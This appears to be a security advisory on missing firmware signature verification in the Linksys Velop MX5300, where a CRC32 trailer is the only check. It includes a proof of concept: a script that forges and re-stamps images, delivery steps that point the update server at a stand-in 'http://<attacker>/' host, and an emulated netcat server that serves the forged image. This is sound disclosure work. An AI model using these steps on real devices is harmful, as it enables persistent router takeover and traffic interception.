# Linksys Velop MX5300 — Firmware update chain performs no signature verification: `.LINKSYS.` magic + POSIX cksum CRC32 are the only integrity checks

| Field | Value |
|---|---|
| CVE ID | Pending (reserved) |
| CWE | CWE-347 (Improper Verification of Cryptographic Signature); secondary CWE-353 (Missing Integrity Check), CWE-345 (Insufficient Verification of Data Authenticity) |
| CVSS 3.1 | 6.8 `CVSS:3.1/AV:A/AC:L/PR:H/UI:N/S:U/C:H/I:H/A:H` (LAN admin-authenticated delivery paths exercised here; 7.2 with `AV:N` where the admin UI is reachable remotely) |
| Affected firmware | `FW_MX5300_1.1.10.208526_prod.img` (1.1.10.208526, platform `bronx`, built 2021-09-16) |
| SHA-256 | `a070580173435b5d5af6ba8bd66e18c6489d1e23f5d622d96d3008b1726a85b5` |
| Vendor | Linksys (Belkin International) |
| Firmware ID | B08-03 |
| Report date | 2026-12-29 |

## Summary

Firmware 1.1.10.208526 of the Linksys Velop MX5300 (IPQ807x, ARMv7/uClibc) installs firmware images
without any cryptographic signature verification. Both update paths — the cloud/auto updater
`/usr/sbin/fwupd` and the web-upload flash script `/usr/sbin/update` — hand the image to
`/usr/sbin/fwcc verify_signature`, whose only checks are the `.LINKSYS.` magic string of the 256-byte
image trailer and a POSIX `cksum` CRC32 stored next to it; the GPG branch of the script is dead in this
build (`/etc/fwcaps.sig`, `gpg`, `fwkey` and `/etc/keydata` do not exist). Anyone who can supply an image —
an attacker holding the admin password (web upload, or JNAP `UpdateFirmwareNow` with an attacker-chosen
`http:` update-server URL) or anyone who controls the update infrastructure — installs arbitrary firmware by
re-stamping 8 trailer bytes. Confirmed in full-system QEMU with the unmodified vendor userland: a tampered,
re-stamped image passes the vendor gate and `/usr/sbin/update` proceeds to the flash stage, and the vendor
`fwupd` fetches that image over plaintext HTTP from a fake update server and reports
`Image verification succeeded`.

## Vulnerability Details

### Update chain (all paths in the rootfs)

| Path | Entry | Verification | Write |
|---|---|---|---|
| Cloud / auto OTA | `fwupd -m N [-u URL]` (`etc/init.d/service_autofwup.sh:121,123`) | shell command `"/usr/sbin/fwcc verify_signature <file> > /dev/null"` built and executed in `fwupd` 0x1df30–0x1df64 (snprintf 0x1df48, exec PLT 0x130b4 at 0x1df50, `job->verified = (status == 0)` at 0x1df54–0x1df64) | internal NAND flasher (`libnand-writer.so`) |
| Web upload | form `www/fwupdate.html:135-137` (`/jcgi/`, `X-JNAP-Action: updatefirmware`, lighttpd Basic auth realm `admin`, `etc/init.d/service_httpd/lighttpd-rainier-conf.lua:49-60`) → `www/ui/cgi/jcgi.cgi:69-70` → `firmware-update.lua` (Lua 5.1 bytecode, constant `update %s > /dev/null 2>&1` at file offset 0x152) | `/usr/sbin/update:62` `source /usr/sbin/fwcc verify_signature $FirmwareImage` | `flash_erase` / `nandwrite` (`update:44,47`) |
| Mesh children | `update_nodes` / `update_slave` (`service_autofwup.sh:111-119`; per the original analysis they run the same `fwupd` → `fwcc` chain; only the MQTT ACL was re-verified) | same `fwcc` | same flasher |

`fwupd` links no cryptographic library (`readelf -d`: libcurl, libstdc++, libhdk, libnand-writer, …; the
binary contains no md5/sha/rsa/evp symbol or string) and the server response's `checksum` field is only
printed (`[fwupd] checksum_ : %s`, 0x1b514), never compared.

### Root cause: `verify_linksys_header()` (`usr/sbin/fwcc:15-65`)

`verify_signature()` (fwcc:264-270) calls `verify_signature_gpg` only if `/etc/fwcaps.sig` exists; in this
production image it does not, so the call goes straight to `verify_linksys_header`:

![image](image/1.png)

Trailer of the stock image (last 256 bytes): `.LINKSYS.` | `01` hdr version | `00040` hdr length | `7MX5300`
SKU | … | bytes 33-40 = `5272FD9A` | byte 41 = `0` (sign_type) | `K0000000` signer | `F03B4F00` kernel offset
(= FIT size 0x3B4F00). `5272FD9A` is exactly `cksum` of the first 59,637,504 bytes (verified on the host),
i.e. the only "authorization" an image carries is a non-cryptographic CRC32 that anyone can recompute.
`sign_type` and `signer` are parsed at :41-42 and never tested; the SKU check is commented out at :56-62.

The GPG branch cannot rescue this: `check_gpg_signature` (fwcc:140-168) needs `gpg` and the key-unwrapping
tool `fwkey`, neither of which is shipped; the trust anchor would be fetched in-band from the update server
(`/api/v2/key`, fwcc:96-138) and, even if enabled, the branch fails open to `verify_linksys_header` unless
the device is a US/production/"signed" unit (fwcc:243-251).

### Second location: the flash script trusts the same gate (`usr/sbin/update:32-70`)

![image](image/2.png)

`update` performs no version, model or signature check of its own: once `source /usr/sbin/fwcc
verify_signature` returns (line 62), the inactive `kernel` / `alt_kernel` MTD partition is erased and the
whole file is written into it (lines 38-40, 44, 47).

### Aggravating factor: attacker-chosen plaintext update server (`firmwareupdate.lua:212-236`)

![image](image/3.png)

The JNAP action `http://linksys.com/jnap/firmwareupdate/UpdateFirmwareNow` (`JNAP/modules/firmwareupdate_server.lua:41-53`)
passes `input.updateServerURL` to `updateNow`, which accepts `http:` URLs and stores them as
`fwup_altserver_uri`; `service_autofwup.sh:96,121` then runs `fwupd -m ${UPDATEMODE} -u ${ALTSERVERURL}`
(default server `https://update1.linksys.com`, `etc/system_defaults:1516`). `fwupd` requests
`/api/v2/fw/update?mac_address=…&installed_version=…` from that URL and downloads whatever `download_url`
the server names — without TLS and, as shown above, without any signature check.

## Proof of Concept

1. **Forge the image** (`poc/forge_linksys_img.py`). The script changes `/etc/version` inside its UBIFS data
   node (`1.1.10.208526` → `9.9.99.999999`, node CRC32 recomputed so the rootfs stays valid) and rewrites the
   trailer checksum; 22 bytes of the 59,637,760 differ from the stock image:
   ```
   python3 -I poc/forge_linksys_img.py FW_MX5300_1.1.10.208526_prod.img restamped.img --stale stale.img
   [+] trailer cksum    : field=5272FD9A recomputed POSIX cksum=5272FD9A (match)
   [+] tampered         : /etc/version at 0x284fa78: b'1.1.10.208526\n' -> b'9.9.99.999999\n'
   [+] UBIFS data node  : offset=0x284fa48 sqnum=23947 len=62 crc f4558b6e -> a707751d
   [+] trailer restamped: 5272FD9A -> EEE463D2
   [+] wrote restamped.img sha256=c2d059c92e2837f147efa7d09f597b1e9ad0d0c11b861ed33fdf177b47bc7b91
   ```
   Re-extracting `restamped.img` with `ubi_reader` yields a rootfs identical to the stock one except
   `/etc/version`. `stale.img` is the control: same content, original trailer.
2. **Deliver it** (device side, needs the admin password):
   - Web UI: `http://192.168.1.1/fwupdate.html` → upload `restamped.img` → `/usr/sbin/update` flashes it; or
   - JNAP: `POST /JNAP/` with `X-JNAP-Action: http://linksys.com/jnap/firmwareupdate/UpdateFirmwareNow` and
     the input field `updateServerURL = http://<attacker>/` (handler `JNAP/modules/firmwareupdate_server.lua:41-45`;
     the exact request encoding and JNAP's authentication were not exercised). The attacker's server answers the
     check request like `poc/emu/www/fw_update.json` (`"version": "9.9.99.999999", "download_url": "http://<attacker>/x.img"`)
     and serves the forged image from `download_url`.
3. **Gate and chain output as produced by the emulated device** — next section.

## Emulation Verification

- **Level**: full-system QEMU (Level 1). The vendor rootfs (FIT 0x0–0x600000 skipped, UBI volume `ubifs`
  extracted with `ubi_reader`) is packed as an initramfs next to a small `/lab` fragment (Debian
  `vmlinuz-6.1.0-50-armmp` + virtio modules, a renamed `br0` NIC, a PoC script); the vendor `/sbin/init`
  runs unmodified and brings up the firmware's own lighttpd. The stock `emu_boot_probe.py` harness gives
  `BootFail` (`emulation_evidence/boot.json`: it stops after 57 s, `no TCP listener on guest port 80`); in
  the manual boot the firmware's lighttpd answers only after ≈125 s and its start-up scripts want a LAN
  interface named `br0`, which the lab provides by renaming the virtio NIC.
- **Command** (full argv in `emulation_evidence/run2-gate/qemu.argv`, driver `poc/emu/launch.py`):
  ```
  bash poc/emu/build_and_run.sh _work/runs/run-gate                  # forge + pack + boot + PoC
  qemu-system-arm -name B08-03-poc -accel tcg -M virt,highmem=off -cpu cortex-a15 -smp 2 -m 960M \
    -kernel vmlinuz-6.1.0-50-armmp -initrd boot-poc.cpio.gz \
    -append 'console=ttyAMA0,115200 rdinit=/lab/entry.sh rootfstype=ramfs loglevel=7 panic=-1 net.ifnames=0' \
    -serial file:console.log -chardev file,id=poc,path=poc.log -device virtserialport,chardev=poc,name=lab.poc \
    -netdev user,id=n0,restrict=on,net=192.168.1.0/24,hostfwd=tcp:127.0.0.1:<port>-192.168.1.1:80 \
    -device virtio-net-device,netdev=n0,mac=52:54:00:08:03:01   (+5 stub NICs, no route to the host/Internet)
  ```
  Boot evidence: `GET /` → `HTTP/1.1 200 OK`, `<title>Linksys Smart Wi-Fi</title>` (`emulation_evidence/full/root-http.raw`,
  and `http-first` in `run.log` of each PoC run); `GET /fwupdate.html` → `401 Unauthorized` + Basic
  (`full/update-page.raw`).
- **Observed — vendor gate and flash script** (`poc/emu/poc.sh` sections 1-4, 2026-12-29 06:38–06:42 CST):

  ![image](image/4_emulation.png)

- **Observed — OTA path with a fake update server** (`nc -ll -p 8090 -e /lab/www/serve.sh` inside the guest;
  `fwupd` started with the arguments `service_autofwup.sh:121` uses, 06:45–06:51 CST): the vendor updater sends
  its check request over plaintext HTTP to the `-u` URL, takes `download_url` from the fake JSON answer, fetches
  the forged image (`GET /FW_MX5300_9.9.99.999999_prod.img`, 59,637,760 bytes), passes it to `fwcc`
  (`verify_linksys_header: success`), logs `Image verification succeeded (1)` and enters `Flashing..`:

  ![image](image/5_emulation.png)

| Static claim | Dynamic result |
|---|---|
| No signing facilities in the image (fwcc:266 falls through) | `ls -l /etc/fwcaps.sig /etc/keydata` → No such file; `which gpg fwkey` → exit 1; `syscfg get fwup_gpg_mode` empty |
| Forged image with re-stamped trailer passes the gate | `fwcc verify_signature restamped.img` → console `[fw.sh] verify_linksys_header: success`, exit 0 |
| The stale checksum is rejected (the only enforced property) | `fwcc verify_signature stale.img` → `[fw.sh] Checksum Error`, exit 2 |
| `update` flashes right after the gate | `update restamped.img` → `verify_linksys_header: success` → `Erasing kernel and rootfs partitions` → `Writing kernel and rootfs image …` → `flash_erase: error!: /dev/` (no MTD in the VM) |
| `fwupd -u` talks plaintext HTTP to the given URL, downloads `download_url`, ignores `checksum` | `GET /api/v2/fw/update?…installed_version=1.1.10.208526… HTTP/1.1` to `http://127.0.0.1:8090`, fields echoed, `GET /FW_MX5300_9.9.99.999999_prod.img`, `59637760 / 59637760`, `Image verification succeeded (1)`, `Flashing..` |
| Flashing follows verification | `Flashing..` + `Image: /tmp/var/config/downloads/_1.img` reached; the write itself cannot happen in the VM (vendor helpers needing NAND / the U-Boot environment print `Cannot access MTD device /dev/mtd18` and `Error: environment not initialized`) |

Not verified: the real NAND erase/write and reboot (no MTD device and no U-Boot environment in QEMU `virt`; in
`run4-ota` the two helper messages above appear while the download is still running, and no flash result line
was produced before the lab stopped the VM); the authenticated web-upload and JNAP requests themselves (`fwupd`
was launched by hand with the same arguments the JNAP path produces; the HTTP layer only shows `401` for the
upload page); behaviour of the bootloader, which is not part of the image. `[fwupd exit=0]` in the transcript is
the lab's `timeout` terminating the updater while it waits in the `Flashing..` state (`QuitHandler: sig = 15`),
not a success indicator.

## Impact

An attacker who can make the device install an image — with the admin password, or by controlling
update1.linksys.com / a MITM position for an attacker-chosen `http:` server — gains full, persistent control of
the router at firmware level: backdoors that survive factory resets and firmware re-installs from the same
(unsigned) channel and interception of all traffic passing through it; in a Velop mesh the master's node-update
mechanism (`update_nodes`) would distribute whatever image it was given. The CRC32 trailer is no obstacle:
forging needs 8 bytes and no secret. There is also no anti-rollback at the gate (`update` has no version check;
`fwupd` only trusts the version an attacker-controlled server advertises), so older vulnerable firmware can be
re-installed as well.

## Suggested Remediation

1. Verify a vendor signature (e.g. ECDSA/RSA-2048+ or Ed25519) over the complete image with a public key stored
   read-only on the device, and make the update paths fail closed when it is missing or invalid.
2. Remove the CRC-only fallback (`verify_linksys_header`) from the trust decision; ship the verification
   tooling and trust anchor inside the signed image instead of fetching the key from the update server.
3. Enforce HTTPS with certificate pinning for update servers, reject `http:` in `UpdateFirmwareNow`, verify
   the `checksum` field, and add version (anti-rollback) and SKU checks before flashing.

## Verification notes

- Re-verified against the real file (sha256 matches): fwcc:15-65 / 222-253 / 264-270, update:32-70,
  firmwareupdate.lua:212-236, JNAP module :41-53, system_defaults:1516, mosquitto `strict.acl:16-17`,
  `service_autofwup.sh:176` (`chmod 777 /var/downloads`); trailer bytes 33-41 and `cksum` = 0x5272FD9A;
  `fwupd` call site 0x1df30–0x1df64 (capstone). All consistent with the original analysis report.
- Corrections / additions to the original report: (1) `update_event()` spans service_autofwup.sh:93-127 (not
  90-124); the alternate URL is one-shot (`syscfg unset fwup_altserver_uri`, :108). (2) In `/usr/sbin/update`
  the lines `BootPart = $1` / `FirmwareImage = $2` (:11-12, :34-35) are not assignments in `sh` — the shell
  tries to run commands of those names (`line 70: BootPart: not found` in the transcript); `Update_NAND` works
  only through the globals set at :60/:64. (3) `fwupd` does compare the offered version with `/etc/version`
  before downloading in mode 2 (`build_work_que`, 0x1cc04–0x1cca4); this is not anti-rollback (the server
  chooses the number) but it is why the PoC advertises 9.9.99.999999. (4) There is no `/jcgi/index.cgi`
  symlink; the upload form posts to `/jcgi/` and is handled by `www/ui/cgi/jcgi.cgi`. (5) The update-server
  response format (single JSON object: version, release_date, download_url, checksum, signed, …) was derived
  from the parser at 0x1d5f0–0x1d934 and confirmed in emulation; it was not documented before.
- Emulation evidence from the earlier Codex pass (`emulation_evidence/README_run.md`) was used for the boot /
  HTTP facts; the PoC runs above were added in this pass (details: `emulation_evidence/README_runs.md`).

## References

- Firmware URL: https://downloads.linksys.com/support/assets/firmware/FW_MX5300_1.1.10.208526_prod.img
- Firmware ID: B08-03
- Reproduction: `poc/forge_linksys_img.py`, `poc/emu/` (`build_and_run.sh`, `launch.py`, `poc.sh`, `www/`),
  `poc/make_shots.py`; raw logs: `emulation_evidence/run2-gate/`, `emulation_evidence/run4-ota/`
